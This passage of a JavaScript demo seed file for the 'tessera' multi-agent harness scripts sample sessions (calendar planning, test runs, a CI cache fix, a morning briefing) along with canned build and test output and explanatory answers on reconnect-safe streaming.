  'Mon  09:30–10:00  Stand-up',
  '     14:00–15:00  1:1 with Sam',
  'Tue  09:30–10:00  Stand-up',
  'Wed  09:30–10:00  Stand-up',
  '     11:00–11:30  Dentist',
  'Thu  09:30–10:00  Stand-up',
  '     16:00–17:00  Launch',
  'Fri  (nothing booked)',
].join('\n');
const CAL_TODAY = [
  'Today',
  '  09:30–10:00  Stand-up (video)',
  '  14:00–14:30  Design review: foldable layout',
  '  free after 14:30',
  'Tomorrow',
  '  09:00–12:00  Focus: Android layout',
  'Thursday',
  '  10:00–10:45  Launch checklist',
  '  16:00–17:00  Launch',
].join('\n');
const CI_DIFF = md`
--- a/.github/workflows/ci.yml
+++ b/.github/workflows/ci.yml
@@ -14,6 +14,9 @@ jobs:
     steps:
       - uses: actions/checkout@v4
       - uses: dtolnay/rust-toolchain@stable
+      - uses: Swatinem/rust-cache@v2
+        with:
+          shared-key: tessera
       - run: cargo test --workspace
`;
function seedBotSessions({ t0, today, ago, sonnet, S, bots }) {
  const bot = (id) => bots.find((b) => b.id === id);
  const nova = bot(NOVA), forge = bot(FORGE), scout = bot(SCOUT);
  const roomSources = [SOURCES[0], SOURCES[1], SOURCES[3]];
  const briefingAt = briefingRunAt(t0);
  return [
    S({
      id: 'ses_4b7d2e9a0c15', title: 'Launch planning', kind: 'channel', members: [NOVA, FORGE, SCOUT], model: sonnet,
      created: today(80 * MIN), updated: today(60 * MIN),
      items: [
        U('@scout what are other self-hosted agent tools doing for multi-agent? @forge is main green?'),
        BA(scout, TH('Two questions; mine is how other self-hosted agent tools handle multi-agent. Search, then summarise the patterns rather than listing products.'),
          'Looking.', CALL('call_01', 'web_search', { query: 'self-hosted agent harness multi-agent rooms hand-off' })),
        R('call_01', 'web_search', searchResultText('self-hosted agent harness multi-agent rooms hand-off', [...roomSources, SOURCES[2]])),
        BA(scout, md`
Three patterns keep coming up:

- **Rooms with hand-offs:** agents share a thread and @mention each other to pass the floor, with a cap on turns per message ([Hivemind](${roomSources[0].url}))
- **Private agent-to-agent threads** the user can audit, each agent keeping its own tools and memory ([Quorum 0.9](${roomSources[1].url}))
- **Supervisor/worker:** one coordinator talks to the user and the workers never do ([Relay docs](${roomSources[2].url}))

We already do the first two. Nobody I found has per-bot permission modes, which is worth a line in the launch post. Confidence: medium, since two of the three are changelogs rather than docs.`),
        BA(forge, TH("Is main green: run the suite, don't guess."), 'Checking.', CALL('call_02', 'bash', { command: 'cargo test --workspace' })),
        R('call_02', 'bash', WORKSPACE_TEST_OUTPUT, { details: { exit_code: 0 } }),
        BA(forge, 'Green. 21 passed, 0 failed, 14.8s. CI has been clean since the reconnect fix.'),
        U('Nice. Nova, put the launch checklist on my Thursday.'),
        BA(nova, TH('Thursday is launch day; the checklist should come before the 16:00 launch with time to act on it. 10:00 for 45 minutes, with a reminder.'),
          'On it!', CALL('call_03', 'calendar', { action: 'add', title: 'Launch checklist', when: 'Thursday 10:00', duration: '45m', reminder: '15m' })),
        R('call_03', 'calendar', 'Added "Launch checklist" on Thursday, 10:00–10:45 (reminder 15 minutes before).'),
        BA(nova, md`
Done! **Launch checklist** is on Thursday at 10:00 for 45 minutes, with a reminder 15 minutes before.

I've added what's open so far:
- Scout's multi-agent comparison, for the launch post
- A final \`cargo test --workspace\` on the release tag

@forge, anything on the build side that should go on the list?`),
        BA(forge, 'Two: tag `v0.2.0` once the FTS5 migration merges, and bump the NDK for the Android build. Add those.'),
      ],
    }),
    S({
      id: 'ses_d4f0b7e21a93', title: dmTitle(nova, forge), kind: 'channel', bot_id: FORGE, members: [NOVA, FORGE],
      model: forge.model, thinking: forge.thinking, permission: forge.permission, cwd: forge.cwd,
      created: today(3 * HOUR + 10 * MIN), updated: today(3 * HOUR),
      items: [
        UB(NOVA, "Hi Forge, the user wants build status in tomorrow's morning briefing. Is main green, and is anything flaky?"),
        A(TH('Run the suite rather than trusting the last CI badge.'), 'Running the suite.', CALL('call_01', 'bash', { command: 'cargo test --workspace' })),
        R('call_01', 'bash', WORKSPACE_TEST_OUTPUT, { details: { exit_code: 0 } }),
        A('Green: 21 passed, 0 failed, 14.8s. One test was flaky last week (`reconnect_resumes_since_seq`, 3 in 50 runs); the fix landed and it has passed 500 of 500 since. Nothing else.'),
        UB(NOVA, "Thanks! Anything the user needs to decide before Thursday's launch?"),
        A(TH('Only one open decision on my side: whether 0.2 ships with the FTS5 migration.'),
          'One: whether 0.2 ships with the FTS5 search migration or waits for 0.2.1. It is done and tested. I would ship it.'),
      ],
    }),
    S({
      id: 'ses_6f2c0a9d3e18', title: 'Plan my week', bot_id: NOVA, model: sonnet, cwd: nova.cwd, permission: nova.permission,
      created: ago(DAY + 35 * MIN), updated: ago(DAY),
      items: [
        U('Plan my week. Launch is Thursday, and I want two focused mornings for the Android layout work.'),
        A(TH("Two deep-work mornings plus a launch on Thursday. Check the calendar first so I don't double-book anything."),
          'Let me look at your week first.', CALL('call_01', 'calendar', { action: 'list', range: 'this week' })),
        R('call_01', 'calendar', CAL_WEEK),
        A(TH('Tuesday morning is free. Wednesday is broken up by the dentist at 11:00. Keep Thursday calm for the launch.'), md`
Here's a week that protects your focus time and keeps Thursday calm:

| Day | Morning | Afternoon |
|---|---|---|
| Mon | Stand-up, then admin | 1:1 with Sam |
| Tue | **Focus: Android layout** (10:00–12:30) | Reviews |
| Wed | **Focus: Android layout** (09:00–11:00) | Launch prep |
| Thu | Stand-up, then a buffer | **Launch** at 16:00 |
| Fri | Retro | Light, on purpose |

The dentist at 11:00 on Wednesday cuts your second focus block short. If you can move it, Wednesday becomes a full morning.

I've blocked Tuesday's focus time already. Shall I try to move the dentist?`),
        U('Move the dentist to next week if you can.'),
        A('Moving it now.', CALL('call_02', 'calendar', { action: 'move', event: 'Dentist', to: 'next Tuesday 16:30' })),
        R('call_02', 'calendar', 'Moved "Dentist" to Tuesday next week, 16:30–17:00. The practice sent a confirmation email.'),
        A("Done! The dentist is now next Tuesday at 16:30, and the confirmation is in your inbox. That frees Wednesday morning completely, so both focus blocks are 09:00–12:00. I'll remind you the evening before each one."),
        LEARNED([
          { kind: 'profile', action: 'added', text: 'Protects mornings for deep work; prefers two focus blocks a week' },
          { kind: 'profile', action: 'updated', text: 'Dentist: Dr. Okafor, afternoons only' },
          { kind: 'note', action: 'added', text: 'Launch is on Thursday at 16:00; keep that day calm' },
          { kind: 'skill', action: 'updated', text: 'weekly-planning' },
          { kind: 'note', action: 'removed', text: 'Stand-up moved to 09:30' },
        ]),
      ],
    }),
    S({
      id: 'ses_9e41b7d05c2a', title: 'Why is CI slow?', bot_id: FORGE, model: forge.model, thinking: forge.thinking, permission: forge.permission, cwd: forge.cwd,
      created: today(5.5 * HOUR), updated: today(5 * HOUR),
      items: [
        U('Why is CI slow? The workflow takes 14 minutes now; it used to be 5.'),
        A(TH('14 minutes versus 5 is almost always the cache. Check the workflow for a cache step.'), 'Checking the workflow.',
          CALL('call_01', 'bash', { command: 'grep -nE "cache|sccache" .github/workflows/ci.yml; echo "exit=$?"' })),
        R('call_01', 'bash', 'exit=1', { details: { exit_code: 0 } }),
        A(TH('No cache step at all. Confirm with a cold build timing.'),
          CALL('call_02', 'bash', { command: 'cargo clean -q && cargo build --workspace --timings 2>&1 | tail -n 2' })),
        R('call_02', 'bash', '    Finished `dev` profile [unoptimized + debuginfo] target(s) in 10m 48s\n      Timing report saved to target/cargo-timings/cargo-timing.html', { details: { exit_code: 0 } }),
        A(md`
No build cache. Every run compiles all 341 crates cold: about 11 of your 14 minutes.

Fix:

~~~yaml
- uses: Swatinem/rust-cache@v2
  with:
    shared-key: tessera
~~~

Expect about 4 minutes on warm runs. Want it?`),
        U('Do it.'),
        A('Adding it.', CALL('call_03', 'edit', {
          path: '.github/workflows/ci.yml',
          old_string: '      - uses: dtolnay/rust-toolchain@stable\n',
          new_string: '      - uses: dtolnay/rust-toolchain@stable\n      - uses: Swatinem/rust-cache@v2\n        with:\n          shared-key: tessera\n',
        })),
        R('call_03', 'edit', 'Edited .github/workflows/ci.yml: 1 replacement (+3 −0)', { details: { diff: CI_DIFF } }),
        A('Done, on branch `ci/rust-cache`. First run warms the cache; after that about 4 minutes. Not pushed.'),
      ],
    }),
    S({
      id: BRIEFING_SESSION_ID, title: 'Morning briefing', kind: 'job', bot_id: NOVA, model: sonnet, cwd: HOME, permission: 'default',
      created: briefingAt + 2000, updated: briefingAt + 1.4 * MIN,
      items: [
        UB(`job:${BRIEFING_JOB_ID}`, BRIEFING_PROMPT),
        A(TH('Scheduled briefing. Calendar first, then inbox, then the news feeds; keep it to one screen.'),
          'Pulling today together.', CALL('call_01', 'calendar', { action: 'list', range: 'today' })),
        R('call_01', 'calendar', CAL_TODAY),
        A(briefingText()),
      ],
    }),
  ];
}

// ─── scenario content ───────────────────────────────────────────────────────
const WORKSPACE_TEST_OUTPUT = [
  ...['proto', 'core', 'client', 'server', 'cli'].map((c) => `   Compiling tessera-${c} v0.1.0 (/home/user/projects/tessera/crates/${c})`),
  '    Finished `test` profile [unoptimized + debuginfo] target(s) in 14.82s',
  testBlock('unittests src/lib.rs (target/debug/deps/tessera_core-3b1f0c9a8e2d4f61)', CORE_TESTS, '0.41'),
  testBlock('unittests src/lib.rs (target/debug/deps/tessera_proto-9c2e7d1a0b3f5e88)',
    ['tests::model_ref_parse', 'tests::request_roundtrip', 'tests::server_message_shapes'], '0.00'),
  testBlock('unittests src/main.rs (target/debug/deps/tessera_server-5d0c2f8e1a7b9c34)',
    ['pair::tests::code_is_single_use', 'pair::tests::expired_code_is_rejected', 'ws::tests::accepts_bearer_header',
      'ws::tests::accepts_query_token', 'ws::tests::events_reach_every_connection', 'ws::tests::rejects_missing_token'], '0.18'),
].join('\n').trimEnd();
const SERVER_TEST_OUTPUT = [
  ...['proto', 'core', 'server'].map((c) => `   Compiling tessera-${c} v0.1.0 (/home/user/projects/tessera/crates/${c})`),
  '    Finished `test` profile [unoptimized + debuginfo] target(s) in 11.37s',
  testBlock('unittests src/main.rs (target/debug/deps/tessera_server-5d0c2f8e1a7b9c34)',
    ['pair::tests::code_is_single_use', 'pair::tests::expired_code_is_rejected', 'pair::tests::rate_limit_after_five_attempts',
      'static_files::tests::spa_fallback_serves_index', 'ws::tests::accepts_bearer_header', 'ws::tests::accepts_query_token',
      'ws::tests::events_reach_every_connection', 'ws::tests::lagged_receiver_gets_notice', 'ws::tests::rejects_missing_token'], '0.62'),
].join('\n').trimEnd();
const BUILD_OUTPUT = [
  '   Compiling proc-macro2 v1.0.101', '   Compiling serde v1.0.228', '   Compiling tokio v1.48.0',
  '   Compiling rusqlite v0.37.0', '   Compiling axum v0.8.6',
  ...['proto', 'core', 'server', 'cli'].map((c) => `   Compiling tessera-${c} v0.1.0 (/home/user/projects/tessera/crates/${c})`),
  '    Finished `release` profile [optimized] target(s) in 1m 12s',
].join('\n');
const FAIL_OUTPUT = [
  '   Compiling tessera-core v0.1.0 (/home/user/projects/tessera/crates/core)',
  '    Finished `test` profile [unoptimized + debuginfo] target(s) in 6.02s',
  '     Running unittests src/lib.rs (target/debug/deps/tessera_core-3b1f0c9a8e2d4f61)', '',
  'running 12 tests',
  ...CORE_TESTS.map((n) => `test ${n} ... ${n.endsWith('since_seq_returns_tail') ? 'FAILED' : 'ok'}`), '',
  'failures:', '', '---- store::tests::since_seq_returns_tail stdout ----', '',
  "thread 'store::tests::since_seq_returns_tail' panicked at crates/core/src/store.rs:214:9:",
  'assertion `left == right` failed', '  left: [4, 5, 6]', ' right: [5, 6]',
  'note: run with `RUST_BACKTRACE=1` environment variable to display a backtrace', '', '',
  'failures:', '    store::tests::since_seq_returns_tail', '',
  'test result: FAILED. 11 passed; 1 failed; 0 ignored; 0 measured; 0 filtered out; finished in 0.38s', '',
  'error: test failed, to rerun pass `-p tessera-core --lib`',
].join('\n');
const DEPLOY_OUTPUT = [
  '==> Building tessera 0.1.0 (release, x86_64-unknown-linux-musl)',
  '==> Uploading tessera-0.1.0-x86_64-linux.tar.gz (8.4 MB) to staging.internal',
  '==> Restarting tessera.service on staging.internal',
  '==> Health check https://staging.internal/api/health ... ok (protocol 1)',
  'Deployed 0.1.0 to staging in 38s',
].join('\n');

const MAIN_OLD = md`
use std::process::ExitCode;

use tessera_cli::{run, Cli};

fn main() -> ExitCode {
    let cli = Cli::parse_args();
    let rt = match tokio::runtime::Builder::new_multi_thread().enable_all().build() {
        Ok(rt) => rt,
        Err(err) => {
            eprintln!("failed to start runtime: {err}");
            return ExitCode::FAILURE;
        }
    };
    match rt.block_on(run(cli)) {
        Ok(()) => ExitCode::SUCCESS,
        Err(err) => {
            eprintln!("error: {err:#}");
            ExitCode::FAILURE
        }
    }
}`;
const MAIN_NEW = md`
use anyhow::Context;

use tessera_cli::{init_tracing, run, Cli};

#[tokio::main]
async fn main() -> anyhow::Result<()> {
    let cli = Cli::parse_args();
    init_tracing(cli.verbose);
    run(cli).await.context("tessera exited with an error")
}`;
const MAIN_DIFF = md`
--- a/src/main.rs
+++ b/src/main.rs
@@ -1,21 +1,10 @@
-use std::process::ExitCode;
+use anyhow::Context;
 
-use tessera_cli::{run, Cli};
+use tessera_cli::{init_tracing, run, Cli};
 
-fn main() -> ExitCode {
+#[tokio::main]
+async fn main() -> anyhow::Result<()> {
     let cli = Cli::parse_args();
-    let rt = match tokio::runtime::Builder::new_multi_thread().enable_all().build() {
-        Ok(rt) => rt,
-        Err(err) => {
-            eprintln!("failed to start runtime: {err}");
-            return ExitCode::FAILURE;
-        }
-    };
-    match rt.block_on(run(cli)) {
-        Ok(()) => ExitCode::SUCCESS,
-        Err(err) => {
-            eprintln!("error: {err:#}");
-            ExitCode::FAILURE
-        }
-    }
+    init_tracing(cli.verbose);
+    run(cli).await.context("tessera exited with an error")
 }
`;

const WS_SRC = md`
    loop {
        tokio::select! {
            msg = socket.recv() => match msg {
                Some(Ok(Message::Text(text))) => handle_text(&state, &mut socket, text).await?,
                Some(Ok(Message::Close(_))) | None => break,
                Some(Ok(_)) => {}
                Some(Err(err)) => return Err(err.into()),
            },
            event = events.recv() => {
                let event = event?;
                send_json(&mut socket, &ServerMessage::Event { event }).await?;
            }
        }
    }
    Ok(())
}`;
const WS_OLD = md`
            event = events.recv() => {
                let event = event?;
                send_json(&mut socket, &ServerMessage::Event { event }).await?;
            }`;
const WS_NEW = md`
            event = events.recv() => match event {
                Ok(event) => send_json(&mut socket, &ServerMessage::Event { event }).await?,
                Err(broadcast::error::RecvError::Lagged(missed)) => {
                    // The client resynchronises with get_session { since_seq },
                    // so dropping live events is safe; dropping the socket is not.
                    tracing::warn!(%device, missed, "event receiver lagged; client will resync");
                    let notice = Event::Notice { session_id: None, level: NoticeLevel::Warning, message: format!("Missed {missed} live events; resyncing") };
                    send_json(&mut socket, &ServerMessage::Event { event: notice }).await?;
                }
                Err(broadcast::error::RecvError::Closed) => break,
            },`;
const WS_DIFF = md`
--- a/crates/server/src/ws.rs
+++ b/crates/server/src/ws.rs
@@ -52,8 +52,15 @@ async fn serve_socket(state: AppState, mut socket: WebSocket, device: DeviceId) -> Result<()> {
                 Some(Err(err)) => return Err(err.into()),
             },
-            event = events.recv() => {
-                let event = event?;
-                send_json(&mut socket, &ServerMessage::Event { event }).await?;
-            }
${WS_NEW.split('\n').map((l) => '+' + l).join('\n')}
         }
     }
`;

function demoFinal(denied) {
  return md`
## Demo complete

Here's what just happened, end to end:

1. **Planned** the work in the task ledger (goal, plan, done criteria)
2. **Baselined** with \`cargo test --workspace\`: 21 passed, 0 failed
3. **Edited** \`src/main.rs\` to use \`#[tokio::main]\` and \`anyhow\` instead of a hand-built runtime
4. ${denied ? '**Skipped** clearing `~/.cache/rust-analyzer`, because you denied it' : '**Cleared** `~/.cache/rust-analyzer` after you approved it'}

~~~rust
#[tokio::main]
async fn main() -> anyhow::Result<()> {
    let cli = Cli::parse_args();
    init_tracing(cli.verbose);
    run(cli).await.context("tessera exited with an error")
}
~~~

| Step | Tool | Result |
|---|---|---|
| Plan | \`task\` | 4 items |
| Baseline | \`bash\` | 21 passed |
| Refactor | \`edit\` | +6 −17 |
| Cleanup | \`bash\` (${denied ? 'denied' : 'approved'}) | ${denied ? 'skipped' : 'freed 1.3 GB'} |

The entry point is now 10 lines instead of 21, and errors keep their context all the way up. A natural next step is a \`cargo clippy --workspace\` pass; say the word and I'll run it.`;
}

const TEST_ANSWER = md`
All 9 tests in \`tessera-server\` pass (0.62s).

- **Pairing:** single-use codes, expiry and rate limiting are covered
- **WebSocket auth:** query token, bearer header, and missing-token rejection
- \`lagged_receiver_gets_notice\` confirms slow clients are told to resync instead of being dropped

Nothing flaky showed up in this run. For more confidence I can loop the WebSocket tests 100 times with \`--test-threads=1\`.`;
const BUILD_ANSWER = md`
Release build succeeded in 1m 12s with no warnings.

| Artifact | Size |
|---|---:|
| \`target/release/tessera\` | 18.4 MB |
| stripped | 11.9 MB |

~~~sh
strip target/release/tessera && ls -lh target/release/tessera
~~~

If size matters for the Android sidecar, \`opt-level = "z"\` plus \`lto = "fat"\` in \`[profile.release]\` usually saves another 25-30%.`;
const EDIT_ANSWER = md`
Fixed. The WebSocket loop treated a lagged broadcast receiver as a fatal error, so any client that fell more than 256 events behind (a phone on a slow connection during a long stream) was disconnected mid-turn.

**Change** in \`crates/server/src/ws.rs\`:

- \`RecvError::Lagged\` now sends a warning notice and keeps the socket open; the client resyncs with \`get_session { since_seq }\`
- \`RecvError::Closed\` ends the loop cleanly instead of bubbling up as an error

~~~rust
Err(broadcast::error::RecvError::Lagged(missed)) => {
    tracing::warn!(%device, missed, "event receiver lagged; client will resync");
    send_json(&mut socket, &ServerMessage::Event { event: notice }).await?;
}
~~~

I haven't run the tests yet. Want me to run \`cargo test -p tessera-server\` and add a regression test that forces a lag with a tiny channel?`;
const ERROR_ANSWER = md`
## One failing test: \`store::tests::since_seq_returns_tail\`

The command exited with code **101** (cargo's "tests failed" status). 11 of 12 tests pass; the failure is an off-by-one:

- the test appends entries 1 to 6 and asks for everything after \`seq = 4\`
- it expects \`[5, 6]\` but got \`[4, 5, 6]\`

So the query is inclusive. In \`crates/core/src/store.rs\` the SQL uses \`seq >= ?2\`, while the protocol says entries **after** \`since_seq\`:

~~~rust
// before
"SELECT body FROM entries WHERE session_id = ?1 AND seq >= ?2 ORDER BY seq"
// after
"SELECT body FROM entries WHERE session_id = ?1 AND seq > ?2 ORDER BY seq"
~~~

This matters beyond the test: every reconnecting client receives its last entry twice. Clients dedupe by \`seq\`, so nobody noticed, but it's wasted bandwidth and a latent bug. Shall I make the one-character fix and re-run the suite?`;
function approvalAnswer(deploy, denied) {
  if (deploy && denied) return 'OK, not deploying. Nothing was built or uploaded. When you are ready, `./scripts/deploy.sh staging --dry-run` shows exactly what would change without touching the server.';
  if (deploy) return md`
Deployed **0.1.0** to staging in 38s.

- Health check passed (\`/api/health\` reports protocol 1)
- The previous release is kept on the host; roll back with \`./scripts/deploy.sh staging --rollback\`

I didn't touch production. Want me to watch the staging logs for a few minutes before you promote it?`;
  if (denied) return "Understood: I left `previews` and `drafts` untouched. If disk space is the concern, `cargo sweep --time 14` removes only build artifacts older than two weeks.";
  return md`
Done. \`previews\` and \`drafts\` are gone (2.1 MB freed). If disk space keeps being a problem, \`cargo sweep --time 14\` removes only artifacts older than two weeks.`;
}

const STREAM_THINKING = `The user wants to watch a long answer stream in. Plan: take a baseline with the workspace tests so the tool card shows live output, then write a structured explanation of the streaming path.

What matters for the explanation:
1. The server emits stream_delta events per chunk; the client appends to the part at that index.
2. The transcript follows the tail only while the reader is at the bottom; scrolling up detaches.
3. Tool output arrives as tool_output chunks and is tailed live.
4. Tiles can be resized mid-stream; the scroller must re-pin when its own size changes.

Keep paragraphs short. Include a table of the event types and a small code sample for the client-side follow logic.`;

const STREAM_ANSWER = md`
## How a reply streams, end to end

Here's what happens between the model producing a token and the pixel appearing in your tile.

### 1. The server fans out deltas

Every chunk the provider sends becomes a \`stream_delta\` event. Deltas carry an **index** (which part of the message they extend) and a **kind** — thinking, text or a tool call's arguments. Nothing is buffered on the way: the first token reaches the socket within a few milliseconds.

### 2. The client appends, it never re-renders the world

The store appends each delta to the right part in place. The transcript re-renders markdown at most once per frame, so even nine tiles streaming at once stay smooth. Syntax highlighting waits until a block settles.

### 3. Following the tail

The view stays glued to the bottom **only while you're there**. A \`ResizeObserver\` on the transcript content fires whenever anything grows — text, thinking, tool output, a late image — and snaps the scroll position to the end without animating, so it never lags behind.

~~~ts
const ro = new ResizeObserver(() => {
  if (pinned) scroller.scrollTop = scroller.scrollHeight;
});
ro.observe(content);
~~~

Scroll up with the wheel, a finger, the keyboard or the scrollbar and you're detached: a **Jump to latest** pill counts what's new. Come back down and it re-attaches by itself.

### 4. Events at a glance

| Event | Carries | What you see |
| --- | --- | --- |
| \`stream_started\` | model, speaker | The chat is working (a quiet status line, no text yet) |
| \`stream_delta\` (thinking) | reasoning text | the live thinking window |
| \`stream_delta\` (text) | answer text | the reply, fading in |
| \`tool_started\` / \`tool_output\` | name, output chunks | a tool card with a live tail |
| \`entry_added\` | the finished message | the step collapses into the timeline |

### 5. Resizing mid-stream

Dragging a divider changes the transcript's own height, not its content. A second observer watches the scroller itself, so a tile that shrinks while text pours in keeps its last line in view.

### 6. Why it feels calm

- One activity line says what's happening now ("Running cargo test · 12s").
- Thinking shows only its latest lines while live, then folds into "Thought for 8s".
- Finished steps become a single line with a timeline behind it.

That's the whole path. Scroll up at any point to check the behaviour — the pill will tell you how much you've missed.
`;

const LONG_ANSWER = md`
# Designing reconnect-safe streaming

You asked for the long version, so here is the whole picture: how a client stays consistent with the agent harness across flaky networks, sleeping phones and server restarts, and what each side has to guarantee for that to work.

## 1. Two kinds of data

Everything the server sends falls into one of two buckets:

- **Persisted history**: \`Entry\` values with a per-session \`seq\`. They are durable, ordered and replayable.
- **Ephemeral progress**: stream deltas, tool output chunks and status changes. Useful while you're watching, worthless afterwards.

The whole design follows from treating these differently. History must never be lost or duplicated. Progress can be dropped at any time, as long as the client can rebuild the *current* state with a single request.

## 2. Sequence numbers do the heavy lifting

Each session has a strictly increasing \`seq\`. The client remembers the highest one it has rendered, and after any reconnect it asks for everything after it:

~~~ts
async function resync(sessionId: string, lastSeq: number) {
  const snap = await rpc("get_session", { session_id: sessionId, since_seq: lastSeq });
  for (const entry of snap.entries) store.append(sessionId, entry);
  store.setStreaming(sessionId, snap.streaming ?? null);
  store.setApprovals(sessionId, snap.approvals);
  store.setQueued(sessionId, snap.queued);
}
~~~

Two properties make this safe:

1. **Appends are idempotent on the client.** If an \`entry_added\` event and the snapshot both contain seq 42, the second copy is ignored.
2. **Streaming state is replaced, not merged.** The snapshot's \`streaming\` field is the authoritative in-progress message, so the client throws away whatever partial deltas it had.

The second rule is what lets the server drop deltas freely. A client that missed half a paragraph doesn't need to know which half; it just takes the snapshot.

## 3. What the server has to guarantee

The server side is short but strict:

- Assign \`seq\` and persist the entry **before** broadcasting \`entry_added\`.
- Emit \`stream_ended\` before the final \`entry_added\` of that message, so clients can swap the streaming bubble for the persisted entry without a flicker.
- Never reuse or reorder sequence numbers, even across restarts. The store is the source of truth, not an in-memory counter.
- Keep the in-progress message (content so far plus running tool output) in memory so \`get_session\` can return it.

Here is the core of the broadcast path:

~~~rust
pub async fn append(&self, session: &SessionId, body: EntryBody) -> Result<Entry> {
    let entry = self.store.append(session, body).await?; // assigns seq, fsyncs
    self.events
        .send(Event::EntryAdded { session_id: session.to_string(), entry: entry.clone() })
        .ok(); // no receivers is fine
    Ok(entry)
}
~~~

Note the \`.ok()\` on the send. A broadcast channel with no receivers returns an error, and for us that is not a failure: the entry is already durable.

## 4. Backpressure and slow clients

A phone on a bad connection can fall behind a fast model. With a bounded broadcast channel the slow receiver eventually gets \`RecvError::Lagged(n)\`. The tempting fix is a bigger buffer; the right fix is to treat lag as a resync trigger:

~~~rust
match events.recv().await {
    Ok(event) => send_json(&mut socket, &ServerMessage::Event { event }).await?,
    Err(RecvError::Lagged(missed)) => {
        tracing::warn!(missed, "client lagged; asking it to resync");
        send_json(&mut socket, &resync_notice(missed)).await?;
    }
    Err(RecvError::Closed) => break,
}
~~~

The client sees the notice, calls \`get_session\` for its open sessions and carries on. Memory stays bounded no matter how slow the client is.

## 5. Reconnect policy on the client

Reconnection is where most bugs live, so keep the policy boring:

- Exponential backoff with full jitter, starting at 250 ms and capped at 10 s.
- Reset the backoff only after the connection has been **healthy for a few seconds**, not on the first successful handshake. Otherwise a server that accepts and immediately drops connections causes a tight loop.
- On every successful connect, send \`hello\` first, then resync every session the user has open.
- Try endpoints in order (LAN first, then remote) and remember which one worked.

~~~ts
function nextDelay(attempt: number): number {
  const cap = Math.min(10_000, 250 * 2 ** attempt);
  return Math.random() * cap; // full jitter
}
~~~

On mobile, also reconnect eagerly when the page becomes visible again. Background timers are throttled, and waiting for the backoff to fire after unlocking the phone feels broken.

## 6. Approvals and queued messages

Approvals and queued follow-ups are part of the snapshot for the same reason streaming is: they are state the user acts on, and acting on stale state is worse than not acting at all.

- If an approval was answered from another device while this one was offline, the snapshot simply won't list it any more, and the client should dismiss its prompt.
- Answering an approval that no longer exists returns \`not_found\`. Treat that as "someone else already decided", not as an error to show the user.
- Queued follow-ups belong to the session, not the device, so every client shows the same queue.

## 7. Server restarts

If the server restarts mid-turn, the in-memory streaming state is gone. The session comes back as \`interrupted\`, and the next user message resumes it. Tool calls whose outcome is unknown are reported to the model as uncertain rather than silently retried, because re-running \`git push\` or a database migration is never safe to assume.

## 8. Testing it

You can exercise almost all of this without a real network:

~~~sh
# drop every socket and watch clients resync
curl -X POST http://127.0.0.1:7878/__mock/drop

# then throttle to a slow 3G profile in devtools, send "demo",
# and lock/unlock the phone mid-stream
~~~

| Failure | What the client sees | Recovery |
|---|---|---|
| Socket dropped mid-stream | \`close\` event | Reconnect, \`get_session\` with \`since_seq\` |
| Client lagged | Warning notice | Resync open sessions |
| Server restarted | Session is \`interrupted\` | Next message resumes the turn |
| Approval answered elsewhere | Approval missing from snapshot | Dismiss the local prompt |
| Duplicate \`entry_added\` | Same \`seq\` twice | Ignore by \`seq\` |

## Summary

Persist first, broadcast second; number everything that matters; make streaming state replaceable; and treat every anomaly (lag, reconnect, restart) as "resync from the last known \`seq\`". With those four rules the client never needs to reason about *which* events it missed, only about where it left off.
`;

function defaultThinking(text, rec) {
  return `The user is asking: "${truncate(stripMarkdown(text), 90)}". The working directory is ${rec.info.cwd}. ` +
    'I should answer directly with a concrete example rather than a lecture, point out the one trade-off that matters, ' +
    'and offer to apply it instead of editing files unasked.';
}
function defaultAnswer(text, rec) {
  const q = truncate(stripMarkdown(text), 160);
  const cwd = rec.info.cwd;
  const base = path.posix.basename(cwd) || cwd;
  const variant = [...text].reduce((h, c) => (h * 31 + c.codePointAt(0)) >>> 0, 7) % 3;
  if (variant === 0) return md`
Here's how I'd approach it.

> ${q}

The short version: make the behaviour observable first, then change it. In \`${cwd}\` that means a focused test that fails today, a minimal change, and a full \`cargo test --workspace\` run before calling it done.

**Plan**

1. Reproduce it with a small test (or a script, if it isn't unit-testable)
2. Find the narrowest place to change, usually where data is parsed or state changes
3. Make the change, run the affected crate's tests, then the whole workspace
4. Record decisions in the task ledger so they survive compaction

~~~rust
#[tokio::test]
async fn reproduces_the_issue() {
    let harness = TestHarness::start().await;
    let session = harness.create_session().await;
    harness.send(&session, "hello").await;
    let snap = harness.get_session(&session, Some(0)).await;
    assert_eq!(snap.entries.first().map(|e| e.seq), Some(1));
}
~~~

Want me to go ahead in \`${base}\`? I'll run the tests afterwards and report back.`;
  if (variant === 1) return md`
Good question. It mostly depends on where the state should live, so here are the options against what you described (*"${q}"*):

| Option | Pros | Cons |
|---|---|---|
| Keep it in the component | Simple, local | Lost on remount |
| Lift it into the session store | Survives navigation, easy to test | A little more wiring |
| Derive it from the snapshot | Always consistent after reconnect | Needs a server round-trip |

I'd lift it into the store. Solid's fine-grained updates mean only the affected rows re-render:

~~~ts
const [state, setState] = createStore<{ drafts: Record<string, string> }>({ drafts: {} });

export function setDraft(sessionId: string, text: string) {
  setState("drafts", sessionId, text);
}
~~~

- Survives switching sessions and reconnects
- Nothing extra goes over the wire
- Testable without a DOM

Shall I wire it up in \`${base}\`?`;
  return md`
Let me break this down.

You wrote: *"${q}"*

**What's likely going on**

Most of the time this comes down to ordering: two things that look sequential are actually concurrent, and the rare interleaving is the one you're seeing. The fix is rarely more retries; it's making the dependency explicit.

**What I'd check, in order**

- Is anything shared across tasks without a lock or a channel?
- Does any code \`.await\` while holding a \`std::sync::Mutex\` guard?
- Are timeouts measured from the right point (request start vs. last byte)?
- Is there a test that runs the sequence 100 times with \`--test-threads=1\`?

~~~sh
cargo test -p tessera-core -- --test-threads=1 --nocapture 2>&1 | tee /tmp/run.log
rg -n "panicked|FAILED" /tmp/run.log
~~~

If you point me at the file you suspect, I'll read it and give you a concrete answer instead of a checklist.`;
}

function compactionSummary(rec, instructions) {
  const users = rec.entries.filter((e) => e.kind === 'user').map((e) => stripMarkdown(textOf(e.content))).filter(Boolean);
  const assistants = rec.entries.filter((e) => e.kind === 'assistant').length;
  const files = new Set();
  for (const e of rec.entries) {
    if (e.kind !== 'assistant') continue;
    for (const p of e.content) if (p.type === 'tool_call' && p.arguments?.path) files.add(p.arguments.path);
  }
  const lines = [
    '## Summary of earlier conversation', '',
    `**Goal:** ${truncate(users[0] ?? rec.info.title ?? 'n/a', 200)}`, '',
    `**Working directory:** \`${rec.info.cwd}\``, '',
    '**Progress so far**',
    `- ${users.length} user message${users.length === 1 ? '' : 's'} and ${assistants} assistant response${assistants === 1 ? '' : 's'} condensed`,
    `- Files touched: ${files.size ? [...files].map((f) => `\`${f}\``).join(', ') : 'none'}`,
